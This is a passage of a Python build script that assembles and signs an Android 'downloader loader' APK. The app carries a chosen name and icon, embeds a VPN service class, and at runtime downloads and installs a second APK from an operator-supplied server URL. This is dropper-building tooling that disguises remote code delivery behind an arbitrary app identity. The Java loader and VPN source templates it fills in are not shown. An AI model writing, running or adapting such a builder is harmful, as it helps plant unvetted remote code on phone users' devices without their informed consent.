    print(f"[dex_wrap] app_name   = {app_name!r}")
    print(f"[dex_wrap] server_url = {server_url}")
    print(f"[dex_wrap] main_pkg   = {main_pkg}")
    print(f"[dex_wrap] main_act   = {main_act}")

    aapt2       = _find_tool("aapt2")
    d8          = _find_tool("d8")
    zipalign    = _find_tool("zipalign")
    apksigner   = _find_tool("apksigner")
    android_jar = _find_android_jar()
    print(f"[dex_wrap] android.jar -> {android_jar}")

    with tempfile.TemporaryDirectory(prefix="dexwrap_") as _tmp:
        tmp = Path(_tmp)

        # ── 1: Java source -> .class ─────────────────────────────────────────
        print("[dex_wrap] 1/5  compiling Java loader…")
        src_dir = tmp / "src"
        pkg_dir = src_dir.joinpath(*pkg.split("."))
        pkg_dir.mkdir(parents=True)
        (pkg_dir / "MainActivity.java").write_text(
            LOADER_JAVA.format(pkg=pkg, server_url=server_url,
                               main_pkg=main_pkg, main_act=main_act),
            encoding="utf-8",
        )
        (pkg_dir / "BhVpnSvc.java").write_text(
            VPN_JAVA.format(pkg=pkg),
            encoding="utf-8",
        )
        cls_dir = tmp / "classes"
        cls_dir.mkdir()
        _run(
            ["javac", "-encoding", "UTF-8",
             "-cp", str(android_jar), "-source", "8", "-target", "8",
             "-d", str(cls_dir),
             str(pkg_dir / "MainActivity.java"),
             str(pkg_dir / "BhVpnSvc.java")],
            desc="javac",
        )

        # ── 2: .class -> classes.dex ─────────────────────────────────────────
        print("[dex_wrap] 2/5  d8 -> DEX…")
        dex_dir = tmp / "dex"
        dex_dir.mkdir()
        class_files = list(cls_dir.rglob("*.class"))
        _run(
            [d8, "--min-api", str(min_api), "--output", str(dex_dir)]
            + [str(f) for f in class_files],
            desc="d8",
        )
        classes_dex = dex_dir / "classes.dex"
        if not classes_dex.exists():
            raise RuntimeError("d8 did not produce classes.dex")

        # ── 3: manifest -> APK shell (binary XML) ────────────────────────────
        print("[dex_wrap] 3/5  aapt2 link (manifest shell)…")

        # Compile icon if provided
        compiled_res: Path | None = None
        icon_decl = ""
        if icon_path and icon_path.exists():
            try:
                res_dir = tmp / "res" / "mipmap-xxxhdpi"
                res_dir.mkdir(parents=True)
                shutil.copy2(str(icon_path), str(res_dir / "ic_launcher.png"))
                compiled_res = tmp / "compiled_res.zip"
                _run([aapt2, "compile", "--dir", str(tmp / "res"),
                      "-o", str(compiled_res)], desc="aapt2 compile")
                icon_decl = ('android:icon="@mipmap/ic_launcher" '
                             'android:roundIcon="@mipmap/ic_launcher"')
                print(f"[dex_wrap] icon embedded from {icon_path}")
            except Exception as e:
                print(f"[dex_wrap] icon compile failed ({e}), proceeding without icon")
                compiled_res = None
                icon_decl = ""

        manifest = tmp / "AndroidManifest.xml"
        manifest.write_text(
            MANIFEST_XML.format(pkg=pkg, name=app_name, min_api=min_api,
                                icon_decl=icon_decl),
            encoding="utf-8",
        )
        base_apk = tmp / "base.apk"
        link_cmd = [aapt2, "link", "--manifest", str(manifest),
                    "-o", str(base_apk), "-I", str(android_jar)]
        if compiled_res and compiled_res.exists():
            link_cmd += ["-R", str(compiled_res)]
        _run(link_cmd, desc="aapt2 link")

        # ── 4: inject classes.dex ────────────────────────────────────────────
        print("[dex_wrap] 4/5  injecting DEX…")
        merged_apk = tmp / "merged.apk"
        with zipfile.ZipFile(base_apk, "r") as zin, \
             zipfile.ZipFile(merged_apk, "w", compression=zipfile.ZIP_STORED) as zout:
            for info in zin.infolist():
                zout.writestr(info, zin.read(info.filename))
            dex_zi = zipfile.ZipInfo("classes.dex")
            dex_zi.compress_type = zipfile.ZIP_STORED
            dex_zi.external_attr = 0o644 << 16
            zout.writestr(dex_zi, classes_dex.read_bytes())

        # ── 5: zipalign + sign ───────────────────────────────────────────────
        print("[dex_wrap] 5/5  zipalign + apksigner…")
        aligned_apk = tmp / "aligned.apk"
        _run([zipalign, "-p", "-f", "4", str(merged_apk), str(aligned_apk)], desc="zipalign")

        output_apk.parent.mkdir(parents=True, exist_ok=True)
        _run(
            [apksigner, "sign",
             "--ks",          str(keystore),
             "--ks-pass",     f"pass:{KS_PASS}",
             "--ks-key-alias", KS_ALIAS,
             "--key-pass",    f"pass:{KS_PASS}",
             "--out",         str(output_apk),
             str(aligned_apk)],
            desc="apksigner",
        )

    size_mb = output_apk.stat().st_size / (1 << 20)
    print(f"[dex_wrap] Done -> {output_apk}  ({size_mb:.1f} MB)")


# ── CLI ────────────────────────────────────────────────────────────────────────

def _parse(argv: list[str]):
    p = argparse.ArgumentParser(
        description="Build a downloader loader APK (downloads SERVER_URL/main.apk at runtime)",
    )
    p.add_argument("-i", "--input",      type=Path, metavar="APK",
                   help="Unused (kept for compatibility); loader is built from scratch")
    p.add_argument("-o", "--output",     required=True, type=Path, metavar="APK")
    p.add_argument("--server-url",       required=True, metavar="URL",
                   help="Base URL, e.g. https://my.server.com")
    p.add_argument("--main-pkg",         default=None, metavar="PKG",
                   help="Package name of the app to launch after install")
    p.add_argument("--main-act",         default=None, metavar="CLASS",
                   help="Launcher activity class (fully qualified)")
    p.add_argument("--keystore",         type=Path, default=DEFAULT_KS)
    p.add_argument("--name",             default=None, metavar="LABEL")
    p.add_argument("--icon",             type=Path, default=None, metavar="PNG",
                   help="Path to launcher icon PNG to embed in the loader APK")
    p.add_argument("--min-api",          type=int, default=21)
    return p.parse_args(argv)


def main(argv: list[str]) -> int:
    args = _parse(argv)
    try:
        wrap(args.output, args.server_url, args.keystore, args.name, args.min_api,
             args.main_pkg, args.main_act, args.icon)
        return 0
    except Exception as e:
        print(f"ERROR: {e}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
